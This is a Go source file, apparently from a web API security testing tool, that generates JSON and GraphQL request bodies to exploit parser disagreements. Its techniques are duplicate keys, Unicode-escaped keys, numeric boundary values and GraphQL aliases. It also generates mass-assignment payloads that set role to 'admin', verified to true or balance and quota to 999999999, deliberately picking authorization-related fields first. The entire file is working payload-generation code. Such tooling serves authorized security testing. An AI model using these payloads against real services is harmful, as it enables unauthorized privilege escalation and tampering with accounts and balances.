package obfuscation

import (
	"bytes"
	"encoding/json"
	"fmt"
	"sort"
	"strconv"
	"strings"
)

// This file implements the JSON/GraphQL E-graph: one business object is
// represented by many byte strings that a strict parser can disagree about.
// Every representation is emitted from the same input object, so the variants
// are semantically equivalent under at least one parser and syntactically
// conflicting under another. No network code is involved.

// Collision is one E-graph node: a concrete request body plus the semantics a
// first-key-wins and a last-key-wins parser respectively derive from it.
type Collision struct {
	ID            string
	Kind          string
	Body          []byte
	FirstSemantic string
	LastSemantic  string
}

// EGraph groups collision nodes into equivalence classes by last-wins
// semantics. Nodes inside one class are interchangeable for a normal parser
// but can select different values in duplicate-key-sensitive controllers.
type EGraph struct {
	Nodes   []Collision
	Classes map[string][]string
}

// BuildJSONEGraph generates the compact collision set for one JSON object.
// profile is an optional profile/response body whose field names are used for
// mass-assignment variants; its values are never copied into the output.
func BuildJSONEGraph(raw, profile []byte) EGraph {
	graph := EGraph{Classes: make(map[string][]string)}
	base, err := normalizeObject(raw)
	if err != nil {
		return graph
	}
	add := func(kind, id string, body []byte) {
		first, last := semantics(body)
		node := Collision{ID: id, Kind: kind, Body: append([]byte(nil), body...), FirstSemantic: first, LastSemantic: last}
		graph.Nodes = append(graph.Nodes, node)
		graph.Classes[node.LastSemantic] = append(graph.Classes[node.LastSemantic], node.ID)
	}
	add("base", "base", encodeObject(base))

	keys := sortedKeys(base)
	if preferred := preferredCollisionKey(base); preferred != "" {
		add("unicode_escape", "unicode-"+preferred, unicodeKeyObject(base, preferred))
		add("duplicate_key", "duplicate-"+preferred, duplicateKeyObject(base, preferred, privilegedValue(preferred)))
	} else if len(keys) > 0 {
		add("unicode_escape", "unicode-"+keys[0], unicodeKeyObject(base, keys[0]))
		add("duplicate_key", "duplicate-"+keys[0], duplicateKeyObject(base, keys[0], []byte("\"admin\"")))
	}
	for _, key := range numericKeys(base) {
		for index, value := range []string{"1e0", "9007199254740993", "9223372036854775808", "-0.0"} {
			add("numeric_boundary", fmt.Sprintf("numeric-%s-%d", key, index), replaceValueObject(base, key, []byte(value)))
		}
	}
	for _, key := range massAssignmentKeys(profile, base) {
		value := privilegedValue(key)
		add("mass_assignment", "mass-"+key, replaceValueObject(base, key, value))
	}
	if containsQueryKey(base) {
		add("graphql_alias", "graphql-alias", graphqlAliasObject(base))
	}
	return graph
}

func normalizeObject(raw []byte) (map[string]json.RawMessage, error) {
	obj := make(map[string]json.RawMessage)
	if err := json.Unmarshal(bytes.TrimSpace(raw), &obj); err != nil {
		return nil, err
	}
	return obj, nil
}

func encodeObject(obj map[string]json.RawMessage) []byte {
	keys := sortedKeys(obj)
	var buf bytes.Buffer
	buf.WriteByte('{')
	for i, key := range keys {
		if i > 0 {
			buf.WriteByte(',')
		}
		writeKey(&buf, key)
		buf.WriteByte(':')
		buf.Write(bytes.TrimSpace(obj[key]))
	}
	buf.WriteByte('}')
	return buf.Bytes()
}

func sortedKeys(obj map[string]json.RawMessage) []string {
	keys := make([]string, 0, len(obj))
	for key := range obj {
		keys = append(keys, key)
	}
	sort.Strings(keys)
	return keys
}

func duplicateKeyObject(obj map[string]json.RawMessage, key string, duplicate json.RawMessage) []byte {
	clone := make(map[string]json.RawMessage, len(obj)+1)
	for name, value := range obj {
		clone[name] = value
	}
	keys := sortedKeys(clone)
	var buf bytes.Buffer
	buf.WriteByte('{')
	for i, name := range keys {
		if i > 0 {
			buf.WriteByte(',')
		}
		writeKey(&buf, name)
		buf.WriteByte(':')
		buf.Write(bytes.TrimSpace(clone[name]))
		if name == key {
			buf.WriteByte(',')
			writeKey(&buf, name)
			buf.WriteByte(':')
			buf.Write(bytes.TrimSpace(duplicate))
		}
	}
	buf.WriteByte('}')
	return buf.Bytes()
}

func unicodeKeyObject(obj map[string]json.RawMessage, key string) []byte {
	clone := make(map[string]json.RawMessage, len(obj))
	for name, value := range obj {
		clone[name] = value
	}
	escaped := unicodeEscape(key)
	delete(clone, key)
	clone[escaped] = obj[key]
	return encodeObject(clone)
}

func unicodeEscape(value string) string {
	runes := []rune(value)
	if len(runes) == 0 {
		return ""
	}
	// Escaping one leading character is enough for parser-alliance collisions
	// and keeps the node readable: "role" -> "\u0072ole".
	var out strings.Builder
	fmt.Fprintf(&out, "\\u%04x", runes[0])
	out.WriteString(string(runes[1:]))
	return out.String()
}

// preferredCollisionKey targets authorization-relevant fields first; when a
// business object has none, the lexicographically first key is used.
func preferredCollisionKey(obj map[string]json.RawMessage) string {
	for _, key := range sortedKeys(obj) {
		lower := strings.ToLower(key)
		if strings.Contains(lower, "role") || strings.Contains(lower, "admin") ||
			strings.Contains(lower, "verified") || strings.Contains(lower, "status") {
			return key
		}
	}
	if len(obj) == 0 {
		return ""
	}
	return sortedKeys(obj)[0]
}

func replaceValueObject(obj map[string]json.RawMessage, key string, value json.RawMessage) []byte {
	clone := make(map[string]json.RawMessage, len(obj))
	for name, existing := range obj {
		clone[name] = existing
	}
	clone[key] = append(json.RawMessage(nil), value...)
	return encodeObject(clone)
}

func numericKeys(obj map[string]json.RawMessage) []string {
	keys := make([]string, 0)
	for _, key := range sortedKeys(obj) {
		var number json.Number
		decoder := json.NewDecoder(bytes.NewReader(obj[key]))
		decoder.UseNumber()
		if err := decoder.Decode(&number); err == nil && number.String() != "" {
			keys = append(keys, key)
		}
	}
	return keys
}

func massAssignmentKeys(profile []byte, base map[string]json.RawMessage) []string {
	if len(bytes.TrimSpace(profile)) == 0 {
		return nil
	}
	var fields map[string]json.RawMessage
	if err := json.Unmarshal(profile, &fields); err != nil {
		return nil
	}
	keys := make([]string, 0)
	for _, key := range sortedKeys(fields) {
		lower := strings.ToLower(key)
		if strings.Contains(lower, "role") || strings.Contains(lower, "admin") ||
			strings.Contains(lower, "verified") || strings.Contains(lower, "balance") ||
			strings.Contains(lower, "quota") || strings.Contains(lower, "limit") {
			keys = append(keys, key)
		}
	}
	if len(keys) > 4 {
		keys = keys[:4]
	}
	return keys
}

func privilegedValue(key string) json.RawMessage {
	lower := strings.ToLower(key)
	switch {
	case strings.Contains(lower, "role"):
		return json.RawMessage("\"admin\"")
	case strings.Contains(lower, "admin"), strings.Contains(lower, "verified"):
		return json.RawMessage("true")
	default:
		return json.RawMessage("999999999")
	}
}

func containsQueryKey(obj map[string]json.RawMessage) bool {
	for _, key := range sortedKeys(obj) {
		if strings.EqualFold(key, "query") {
			return true
		}
	}
	return false
}

func graphqlAliasObject(obj map[string]json.RawMessage) []byte {
	clone := make(map[string]json.RawMessage, len(obj))
	for key, value := range obj {
		clone[key] = value
	}
	query, _ := json.Marshal("query Collide { a: viewer { role } b: viewer { role: email } }")
	clone["query"] = query
	return encodeObject(clone)
}

func writeKey(buf *bytes.Buffer, key string) {
	// An escaped key is already the JSON string body; an ordinary key must be
	// quoted. This distinction is what makes the E-graph nodes distinct.
	if strings.Contains(key, `\u`) {
		buf.WriteByte('"')
		buf.WriteString(key)
		buf.WriteByte('"')
		return
	}
	quoted, _ := json.Marshal(key)
	buf.Write(quoted)
}

type orderedPair struct {
	key   string
	value json.RawMessage
}

func parseOrdered(decoder *json.Decoder) ([]orderedPair, error) {
	token, err := decoder.Token()
	if err != nil {
		return nil, err
	}
	delim, ok := token.(json.Delim)
	if !ok || delim != '{' {
		return nil, fmt.Errorf("not a JSON object")
	}
	pairs := make([]orderedPair, 0)
	for decoder.More() {
		keyToken, err := decoder.Token()
		if err != nil {
			return nil, err
		}
		key, ok := keyToken.(string)
		if !ok {
			return nil, fmt.Errorf("non-string key")
		}
		var value json.RawMessage
		if err := decoder.Decode(&value); err != nil {
			return nil, err
		}
		pairs = append(pairs, orderedPair{key: key, value: value})
	}
	_, err = decoder.Token() // closing brace
	return pairs, err
}

// firstWinsObject emulates controllers that take the first occurrence of a
// duplicate key, while encoding/json unmarshal emulates last-key-wins.
func firstWinsObject(body []byte) map[string]json.RawMessage {
	pairs, err := parseOrdered(json.NewDecoder(bytes.NewReader(body)))
	out := make(map[string]json.RawMessage, len(pairs))
	if err != nil {
		return out
	}
	for _, pair := range pairs {
		if _, exists := out[pair.key]; !exists {
			out[pair.key] = pair.value
		}
	}
	return out
}

func canonicalMap(values map[string]json.RawMessage) string {
	keys := sortedKeys(values)
	var buf bytes.Buffer
	buf.WriteByte('{')
	for i, key := range keys {
		if i > 0 {
			buf.WriteByte(',')
		}
		quoted, _ := json.Marshal(key)
		buf.Write(quoted)
		buf.WriteByte(':')
		var decoded interface{}
		if err := json.Unmarshal(values[key], &decoded); err == nil {
			encoded, _ := json.Marshal(decoded)
			buf.Write(encoded)
		} else {
			buf.Write(bytes.TrimSpace(values[key]))
		}
	}
	buf.WriteByte('}')
	return buf.String()
}

func semantics(body []byte) (first, last string) {
	first = canonicalMap(firstWinsObject(body))
	var obj map[string]json.RawMessage
	if err := json.Unmarshal(body, &obj); err != nil {
		return first, ""
	}
	return first, canonicalMap(obj)
}

// ParserDisagreement reports whether a duplicate-key or escaped-key body is
// interpreted differently by first-wins and last-wins parsers.
func ParserDisagreement(body []byte) bool {
	first, last := semantics(body)
	return first != "" && last != "" && first != last
}

// FieldValue returns the value seen by the requested parser ("first" or
// "last") for one field, decoded as a JSON value.
func FieldValue(body []byte, field, parser string) interface{} {
	var obj map[string]json.RawMessage
	if strings.EqualFold(parser, "first") {
		obj = firstWinsObject(body)
	} else if err := json.Unmarshal(body, &obj); err != nil {
		return nil
	}
	raw, ok := obj[field]
	if !ok {
		return nil
	}
	var value interface{}
	if err := json.Unmarshal(raw, &value); err != nil {
		return nil
	}
	return value
}

// FloatIntCollision detects a decimal literal that loses integer identity
// when decoded into float64 (for example 9007199254740993 -> ...992).
func FloatIntCollision(body []byte, field string) bool {
	obj, err := normalizeObject(body)
	if err != nil {
		return false
	}
	raw := strings.TrimSpace(string(obj[field]))
	if raw == "" {
		return false
	}
	var number json.Number
	decoder := json.NewDecoder(strings.NewReader(raw))
	decoder.UseNumber()
	if err := decoder.Decode(&number); err != nil {
		return false
	}
	var asFloat float64
	if err := json.Unmarshal(obj[field], &asFloat); err != nil {
		return false
	}
	return strconv.FormatFloat(asFloat, 'f', -1, 64) != number.String()
}
